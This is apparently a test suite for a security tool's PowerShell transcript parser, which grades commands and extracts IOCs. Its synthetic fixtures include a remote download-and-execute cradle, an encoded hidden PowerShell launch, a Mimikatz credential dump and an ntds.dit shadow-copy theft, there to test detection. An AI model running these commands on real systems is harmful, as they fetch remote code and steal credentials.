import { describe, it, expect } from "vitest";
import { detectImportKind } from "../../src/analysis/importDetect.js";
import { parsePsTranscript } from "../../src/analysis/psTranscriptImport.js";
import {
  hostFromTranscriptName,
  parseTranscriptText,
  transcriptTime,
} from "../../src/analysis/psTranscriptParse.js";
import { isScriptRecord } from "../../src/analysis/scriptBlockCommands.js";

// #3694 — PowerShell transcripts, from a Log Analytics custom table (one row per transcript line) and
// from the transcript file itself. Synthetic hosts, users and commands only; the shapes are the real
// ones (header block, `Command start time`, `PS>` / `PS C:\…>` prompts, the host's `$global:?` line).

const SEP = "**********************";
const FILE = String.raw`C:\Transcripts\20990102\PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt`;
const ENC = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";

function header(app: string, pid: string, user = String.raw`CONTOSO\alice`): string[] {
  return [
    "\uFEFF" + SEP,
    "Windows PowerShell transcript start",
    "Start time: 20990102030405",
    `Username: ${user}`,
    `RunAs User: ${user}`,
    "Configuration Name: ",
    "Machine: WS01 (Microsoft Windows NT 10.0.19045.0)",
    `Host Application: ${app}`,
    `Process ID: ${pid}`,
    "PSVersion: 5.1.19041.1",
    SEP,
  ];
}

const TRANSCRIPT_LINES = [
  ...header("powershell.exe -NoLogo", "4242"),
  SEP,
  "Command start time: 20990102030410",
  SEP,
  String.raw`PS C:\Users\alice> whoami`,
  String.raw`contoso\alice`,
  SEP,
  "Command start time: 20990102030420",
  SEP,
  String.raw`PS C:\Users\alice> IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')`,
  SEP,
  "Command start time: 20990102030430",
  SEP,
  String.raw`PS C:\Users\alice> foreach ($p in Get-Process) {`,
  ">> $p.Name",
  ">> }",
  "explorer",
  SEP,
  "Command start time: 20990102030440",
  SEP,
  "PS>$global:?",
  "True",
  SEP,
  "Windows PowerShell transcript end",
  "End time: 20990102030450",
  SEP,
];
const TRANSCRIPT = TRANSCRIPT_LINES.join("\r\n");

/** Log Analytics rows for a transcript, one per line, all inside one TimeGenerated second. */
function rows(lines: string[], file = FILE, computer = "ws01.contoso.example", table = "PSTranscript_CL") {
  return lines.map((RawData, i) => ({
    TimeGenerated: `2099-01-02T03:04:${String(5 + Math.floor(i / 8)).padStart(2, "0")}Z`,
    Computer: computer,
    FilePath: file,
    RawData,
    Type: table,
  }));
}

// Deterministic stand-in for the collector's shuffle: every row arrives in reverse order.
const shuffled = <T>(xs: T[]): T[] => [...xs].reverse();

const jsonl = (rs: object[]): string => rs.map((r) => JSON.stringify(r)).join("\n");

describe("#3694 detection", () => {
  it("claims Log Analytics transcript rows by RawData + a PowerShell_transcript FilePath, any table name", () => {
    expect(detectImportKind("0194_PSTranscript_CL.jsonl", jsonl(rows(TRANSCRIPT_LINES)))).toBe(
      "pstranscript",
    );
    expect(
      detectImportKind("export.json", JSON.stringify(rows(TRANSCRIPT_LINES, FILE, "h", "MyTx_CL"))),
    ).toBe("pstranscript");
  });

  it("claims a transcript .txt with a BOM, and a stored name with a sequence prefix", () => {
    expect(detectImportKind("notes.txt", "\uFEFF" + TRANSCRIPT)).toBe("pstranscript");
    expect(detectImportKind("0007_PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt", TRANSCRIPT)).toBe(
      "pstranscript",
    );
  });

  it("leaves other row shapes alone", () => {
    const other = {
      TimeGenerated: "2099-01-02T03:04:05Z",
      Computer: "h",
      FilePath: "C:\\logs\\app.log",
      RawData: "x",
    };
    expect(detectImportKind("x.jsonl", jsonl([other, other]))).not.toBe("pstranscript");
    const syslog = {
      TimeGenerated: "2099-01-02T03:04:05Z",
      Computer: "h",
      Facility: "auth",
      SyslogMessage: "hi",
    };
    expect(detectImportKind("x.jsonl", jsonl([syslog, syslog]))).toBe("sentinellinux");
    expect(detectImportKind("app.log", "2099-01-02 03:04:05 started\n2099-01-02 03:04:06 ok")).not.toBe(
      "pstranscript",
    );
  });
});

describe("#3694 transcript file (ordered)", () => {
  it("splits at the headers and prompts into one command each, with its own start time", () => {
    const t = parseTranscriptText(TRANSCRIPT, "0007_PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt");
    expect(t.host).toBe("WS01");
    expect(t.file).toBe("PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt");
    expect(t.commands.map((c) => c.command)).toEqual([
      "whoami",
      "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')",
      "foreach ($p in Get-Process) {\n$p.Name\n}",
    ]);
    expect(t.commands.map((c) => c.timestamp)).toEqual([
      "2099-01-02T03:04:10Z",
      "2099-01-02T03:04:20Z",
      "2099-01-02T03:04:30Z",
    ]);
    expect(t.commands[0].header).toMatchObject({ user: String.raw`CONTOSO\alice`, processId: "4242" });
    expect(t.sessions).toHaveLength(1);
    expect(t.sessions[0]).toMatchObject({
      hostApplication: "powershell.exe -NoLogo",
      timestamp: "2099-01-02T03:04:05Z",
    });
  });

  it("starts a new session at each header block, each command keeping its own session's header", () => {
    const text = [
      ...TRANSCRIPT_LINES.slice(0, -3),
      ...header("powershell.exe -NoProfile", "5555", String.raw`CONTOSO\bob`),
      SEP,
      "Command start time: 20990102030500",
      SEP,
      "PS>Get-Date",
    ].join("\n");
    const t = parseTranscriptText(text, "t.txt");
    expect(t.sessions.map((s) => s.header.processId)).toEqual(["4242", "5555"]);
    expect(t.commands.at(-1)).toMatchObject({
      command: "Get-Date",
      header: { user: String.raw`CONTOSO\bob` },
    });
  });

  it("reads the transcript clock only when it is a real date", () => {
    expect(transcriptTime("20990102030405")).toBe("2099-01-02T03:04:05Z");
    expect(transcriptTime("20991302030405")).toBe("");
    expect(hostFromTranscriptName(FILE)).toBe("WS01");
  });
});

describe("#3694 grading — the 4104 script-block tables, on the command alone", () => {
  const parsed = parsePsTranscript(TRANSCRIPT, "PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt", {
    aggregate: true,
  });
  const ev = (needle: string) => parsed.events.find((e) => e.description.includes(needle));

  it("grades a download cradle up, with T1059.001, and scrapes its IOC", () => {
    const e = ev("DownloadString");
    expect(e?.severity).not.toBe("Info");
    expect(e?.mitreTechniques).toContain("T1059.001");
    expect(parsed.iocs.map((i) => i.value)).toContain("198.51.100.7");
  });

  it("keeps a benign command at Info and drops the host's own $global:? line", () => {
    expect(ev("command [CONTOSO\\alice]: whoami")?.severity).toBe("Info");
    expect(parsed.events.some((e) => e.description.includes("$global:?"))).toBe(false);
  });

  it("names the source, host, user and file, and marks the zone-less local clock", () => {
    const e = ev("whoami")!;
    expect(e.sources).toEqual(["PowerShell transcript"]);
    expect(e.asset).toBe("WS01");
    expect(e.message).toContain("Transcript: PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt");
    expect(e.canonical?.time.clockConfidence).toBe("inferred");
    expect(e.canonical?.producer.importer).toBe("pstranscript");
    expect(parsed.localClock).toBe(true);
  });

  it("is not a 4104 script-block record (those finding passes describe compiled script text)", () => {
    expect(isScriptRecord(ev("DownloadString")!)).toBe(false);
  });

  it("grades an encoded PowerShell launch on its own row and never lends it to the commands", () => {
    const text = [
      ...header(`powershell.exe -NoP -W Hidden -EncodedCommand ${ENC}`, "777"),
      SEP,
      "PS>Get-Date",
    ].join("\n");
    const p = parsePsTranscript(text, "t.txt", { aggregate: true });
    const launch = p.events.find((e) => e.description.startsWith("PowerShell transcript session started"));
    expect(launch?.severity).not.toBe("Info");
    expect(launch?.message).toContain("Process ID: 777");
    expect(p.events.find((e) => e.description.includes("Get-Date"))?.severity).toBe("Info");
  });

  it("grades a credential-dumping command High", () => {
    const text = [
      ...header("powershell.exe", "1"),
      SEP,
      "PS>Invoke-Mimikatz -Command 'sekurlsa::logonpasswords'",
    ].join("\n");
    const p = parsePsTranscript(text, "t.txt");
    expect(p.events.find((e) => e.description.includes("Invoke-Mimikatz"))?.severity).toBe("High");
  });

  it("reads CIM shadow-copy creation as NTDS dumping only beside ntds.dit, without changing its grade (#3728)", () => {
    const create =
      "Invoke-CimMethod -ClassName Win32_ShadowCopy -MethodName Create -Arguments @{Volume='C:\\'}";
    const copy = "copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\ntds.dit C:\\x";
    const text = [...header("powershell.exe", "1"), SEP, `PS>${create}; ${copy}`, SEP, `PS>${create}`].join(
      "\n",
    );
    const p = parsePsTranscript(text, "t.txt");
    const commands = p.events.filter((e) => e.description.includes("Win32_ShadowCopy"));
    const withNtds = commands.find((e) => e.description.includes("ntds.dit"));
    const alone = commands.find((e) => !e.description.includes("ntds.dit"));
    expect(withNtds?.mitreTechniques).toContain("T1003.003");
    expect(alone?.mitreTechniques ?? []).not.toContain("T1003.003");
    expect(alone?.severity).toBe("Info"); // a backup product's own call stays untagged and ungraded
  });
});

describe("#3694 Log Analytics rows (unordered)", () => {
  it("rebuilds each transcript by Computer + FilePath even when its rows arrive shuffled", () => {
    const other = String.raw`C:\Transcripts\PowerShell_transcript.WS02.Zz.20990102030405.txt`;
    const all = [
      ...shuffled(rows(TRANSCRIPT_LINES)),
      ...rows(["PS>hostname"], other, "ws02.contoso.example"),
    ];
    const p = parsePsTranscript(jsonl(all), "0194_PSTranscript_CL.jsonl", { aggregate: true });
    expect(p.format).toBe("log-analytics");
    expect(p.transcripts).toBe(2);
    expect(p.total).toBe(all.length);
    const cmds = p.events.filter((e) => e.description.startsWith("PowerShell transcript command"));
    expect(cmds.map((e) => e.asset).sort()).toEqual([
      "ws01.contoso.example",
      "ws01.contoso.example",
      "ws01.contoso.example",
      "ws02.contoso.example",
    ]);
    const who = cmds.find((e) => e.description.includes("whoami"))!;
    expect(who.description).toContain(String.raw`[CONTOSO\alice]`);
    expect(who.timestamp).toBe("2099-01-02T03:04:06.000Z"); // its row's own TimeGenerated (line 16)
    expect(who.canonical?.time.clockConfidence).toBe("recorded");
    expect(p.localClock).toBe(false);
  });

  it("uses a header field only when the whole file agrees on one value", () => {
    const lines = [...header("powershell.exe", "1"), "PS>Get-Date", ...header("powershell.exe", "2")];
    const p = parsePsTranscript(jsonl(rows(lines)), "x.jsonl");
    const cmd = p.events.find((e) => e.description.includes("Get-Date"))!;
    expect(cmd.message).toContain(String.raw`User: CONTOSO\alice`);
    expect(cmd.message).not.toContain("Process ID");
  });

  it("counts rows that are not transcript lines as skipped", () => {
    const stray = { TimeGenerated: "2099-01-02T03:04:05Z", Computer: "h", Message: "other" };
    const p = parsePsTranscript(jsonl([...rows(TRANSCRIPT_LINES), stray]), "x.jsonl");
    expect(p.skipped).toBe(1);
  });

  it("collapses repeats of one command across a host's transcripts, but keeps commands that differ late or in case", () => {
    const long = "Get-ChildItem " + "C:\\a\\".repeat(150);
    const other = String.raw`C:\Transcripts\PowerShell_transcript.WS01.Other1.20990102030405.txt`;
    const lines = [
      ...header("powershell.exe", "1"),
      "PS>Get-Date",
      "PS>GET-DATE",
      `PS>${long}x`,
      `PS>${long}y`,
    ];
    const all = [...rows(lines), ...rows([...header("powershell.exe", "2"), "PS>Get-Date"], other)];
    const p = parsePsTranscript(jsonl(all), "x.jsonl", { aggregate: true });
    const cmds = p.events.filter((e) => e.description.startsWith("PowerShell transcript command"));
    expect(cmds).toHaveLength(4);
    expect(cmds.find((e) => e.description.endsWith(": Get-Date"))?.count).toBe(2);
    const launch = p.events.filter((e) => e.description.startsWith("PowerShell transcript session started"));
    expect(launch).toHaveLength(1);
    expect(launch[0].count).toBe(2);
  });

  it("keeps output and engine error records as one ungraded output row per transcript", () => {
    const lines = [
      ...header("powershell.exe", "1"),
      "PS>Get-Item C:\\x",
      'PS>TerminatingError(Get-Item): "Cannot find path because it does not exist."',
      "mimikatz is not recognized",
      "mimikatz is not recognized",
      "Windows PowerShell transcript end",
      "End time: 20990102030450",
    ];
    const p = parsePsTranscript(jsonl(rows(lines)), "x.jsonl", { aggregate: true });
    expect(p.events.some((e) => e.description.includes("command [CONTOSO\\alice]: TerminatingError"))).toBe(
      false,
    );
    const out = p.events.find((e) => e.description.startsWith("PowerShell transcript output"))!;
    expect(out.severity).toBe("Info");
    expect(out.mitreTechniques).toEqual([]);
    expect(out.message).toContain(
      'TerminatingError(Get-Item): "Cannot find path because it does not exist."',
    );
    expect(out.message!.match(/mimikatz is not recognized/g)).toHaveLength(1);
    expect(out.message).not.toContain("End time");
    expect(out.message).not.toContain("PSVersion");
  });

  it("ties a transcript file's output to the command before it in time", () => {
    const t = parseTranscriptText(TRANSCRIPT, "t.txt");
    expect(t.output?.lines).toEqual(["contoso\\alice", "explorer"]); // `True` is $global:?'s own output
    expect(t.output?.timestamp).toBe("2099-01-02T03:04:10Z");
  });

  it("gives commands the event budget before output, so printed lines never push a command out", () => {
    const files = Array.from(
      { length: 6 },
      (_, i) => String.raw`C:\T\PowerShell_transcript.WS01.F${i}.20990102030405.txt`,
    );
    const outputOnly = files.flatMap((f, i) =>
      rows([...header("powershell.exe", "1"), `printed line ${i}`], f),
    );
    const cmd = rows(
      [...header("powershell.exe", "1"), "PS>Invoke-Thing -Rare"],
      String.raw`C:\T\PowerShell_transcript.WS01.Zz.20990102030405.txt`,
    );
    const p = parsePsTranscript(jsonl([...outputOnly, ...cmd]), "x.jsonl", { aggregate: true, maxEvents: 3 });
    expect(p.events.some((e) => e.description.endsWith(": Invoke-Thing -Rare"))).toBe(true);
    expect(p.groups).toBeGreaterThan(p.kept);
  });

  it("splits long output into whole-line chunks, so a line far into it is still kept", () => {
    const filler = Array.from({ length: 400 }, (_, i) => `line ${i} ${"x".repeat(60)}`);
    const lines = [...header("powershell.exe", "1"), "PS>Get-Stuff", ...filler, "MARKER-AFTER-LONG-OUTPUT"];
    const p = parsePsTranscript(jsonl(rows(lines)), "x.jsonl", { aggregate: true });
    const outs = p.events.filter((e) => e.description.startsWith("PowerShell transcript output"));
    expect(outs.length).toBeGreaterThan(1);
    expect(outs.every((e) => (e.message ?? "").length <= 16_000)).toBe(true);
    expect(outs.some((e) => e.message?.includes("MARKER-AFTER-LONG-OUTPUT"))).toBe(true);
  });

  it("shows the earliest occurrence's transcript on a command collapsed across files, whatever the row order", () => {
    const late = rows(
      [...header("powershell.exe", "9"), "PS>Get-Date"],
      String.raw`C:\T\PowerShell_transcript.WS01.Late.20990102030405.txt`,
    ).map((r) => ({ ...r, TimeGenerated: "2099-01-03T00:00:00Z" }));
    const early = rows(
      [...header("powershell.exe", "8"), "PS>Get-Date"],
      String.raw`C:\T\PowerShell_transcript.WS01.Early.20990102030405.txt`,
    );
    const p = parsePsTranscript(jsonl([...late, ...early]), "x.jsonl", { aggregate: true });
    const cmd = p.events.find((e) => e.description.endsWith(": Get-Date"))!;
    expect(cmd.count).toBe(2);
    expect(cmd.message).toContain("PowerShell_transcript.WS01.Early.");
    expect(cmd.message).toContain("Process ID: 8");
  });
});
